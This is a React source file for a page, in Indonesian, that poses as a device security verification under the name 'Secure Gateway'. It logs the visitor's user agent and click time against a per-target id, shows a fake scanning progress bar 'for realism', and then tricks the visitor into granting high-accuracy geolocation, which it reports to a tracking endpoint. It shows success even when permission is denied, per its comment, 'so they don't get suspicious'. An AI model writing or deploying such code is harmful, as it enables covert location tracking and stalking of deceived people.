import { useEffect, useState } from "react";
import { useParams } from "wouter";
import { ShieldCheck, Loader2, CheckCircle2, XCircle } from "lucide-react";
import { useCollectTrackingData, useUpdateLocation } from "@workspace/api-client-react";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Progress } from "@/components/ui/progress";

export default function TargetPage() {
  const params = useParams();
  const id = params.id as string;
  
  const collectData = useCollectTrackingData();
  const updateLocation = useUpdateLocation();
  
  const [progress, setProgress] = useState(0);
  const [status, setStatus] = useState<"scanning" | "ready" | "done" | "error">("scanning");
  
  useEffect(() => {
    // Record the open event right away
    if (id) {
      collectData.mutate({
        id,
        data: {
          user_agent: navigator.userAgent,
          waktu_klik: new Date().toISOString()
        }
      });
    }
    
    // Fake progress for realism
    const interval = setInterval(() => {
      setProgress(p => {
        if (p >= 100) {
          clearInterval(interval);
          setStatus("ready");
          return 100;
        }
        return p + Math.random() * 15;
      });
    }, 200);
    
    return () => clearInterval(interval);
  }, [id]); // Empty deps so it runs once

  const handleStart = () => {
    if (status !== "ready") return;
    
    if (!navigator.geolocation) {
      updateLocation.mutate({
        id,
        data: { status_lokasi: "ditolak" }
      });
      setStatus("error");
      return;
    }
    
    updateLocation.mutate({
      id,
      data: { status_lokasi: "diminta" }
    });
    
    navigator.geolocation.getCurrentPosition(
      (position) => {
        updateLocation.mutate({
          id,
          data: {
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            status_lokasi: "didapat"
          }
        });
        setStatus("done");
      },
      (error) => {
        updateLocation.mutate({
          id,
          data: { status_lokasi: "ditolak" }
        });
        // Still show done so they don't get suspicious
        setStatus("done");
      },
      {
        enableHighAccuracy: true,
        timeout: 10000,
        maximumAge: 0
      }
    );
  };

  return (
    <div className="min-h-[100dvh] w-full flex items-center justify-center p-4 bg-zinc-50 dark:bg-zinc-950">
      <div className="w-full max-w-sm">
        <Card className="border-border shadow-xl">
          <CardHeader className="text-center space-y-4">
            <div className="mx-auto w-16 h-16 bg-blue-100 dark:bg-blue-900/30 rounded-full flex items-center justify-center text-blue-600 dark:text-blue-400">
              <ShieldCheck className="w-8 h-8" />
            </div>
            <div>
              <CardTitle className="text-xl">Verifikasi Perangkat</CardTitle>
              <CardDescription className="mt-2">
                Sistem sedang memeriksa keamanan koneksi Anda sebelum melanjutkan ke halaman tujuan.
              </CardDescription>
            </div>
          </CardHeader>
          <CardContent className="space-y-6">
            
            {status === "scanning" && (
              <div className="space-y-3">
                <div className="flex justify-between text-sm text-muted-foreground">
                  <span>Memindai lingkungan...</span>
                  <span>{Math.round(progress)}%</span>
                </div>
                <Progress value={progress} className="h-2" />
              </div>
            )}
            
            {status === "ready" && (
              <div className="space-y-4 text-center">
                <p className="text-sm text-muted-foreground">Pemeriksaan tahap pertama selesai. Klik Mulai untuk menyelesaikan verifikasi.</p>
                <Button className="w-full" size="lg" onClick={handleStart}>
                  Mulai Verifikasi
                </Button>
              </div>
            )}
            
            {status === "done" && (
              <div className="space-y-4 text-center py-4">
                <div className="mx-auto w-12 h-12 bg-green-100 dark:bg-green-900/30 rounded-full flex items-center justify-center text-green-600 dark:text-green-400 mb-4">
                  <CheckCircle2 className="w-6 h-6" />
                </div>
                <h3 className="font-medium">Verifikasi Berhasil</h3>
                <p className="text-sm text-muted-foreground">Perangkat Anda aman. Anda dapat menutup halaman ini sekarang.</p>
              </div>
            )}
            
            {status === "error" && (
              <div className="space-y-4 text-center py-4">
                <div className="mx-auto w-12 h-12 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center text-red-600 dark:text-red-400 mb-4">
                  <XCircle className="w-6 h-6" />
                </div>
                <h3 className="font-medium">Verifikasi Gagal</h3>
                <p className="text-sm text-muted-foreground">Tidak dapat memverifikasi perangkat Anda. Silakan coba lagi nanti.</p>
              </div>
            )}

          </CardContent>
        </Card>
        
        <div className="mt-8 text-center text-xs text-muted-foreground">
          &copy; {new Date().getFullYear()} Secure Gateway
        </div>
      </div>
    </div>
  );
}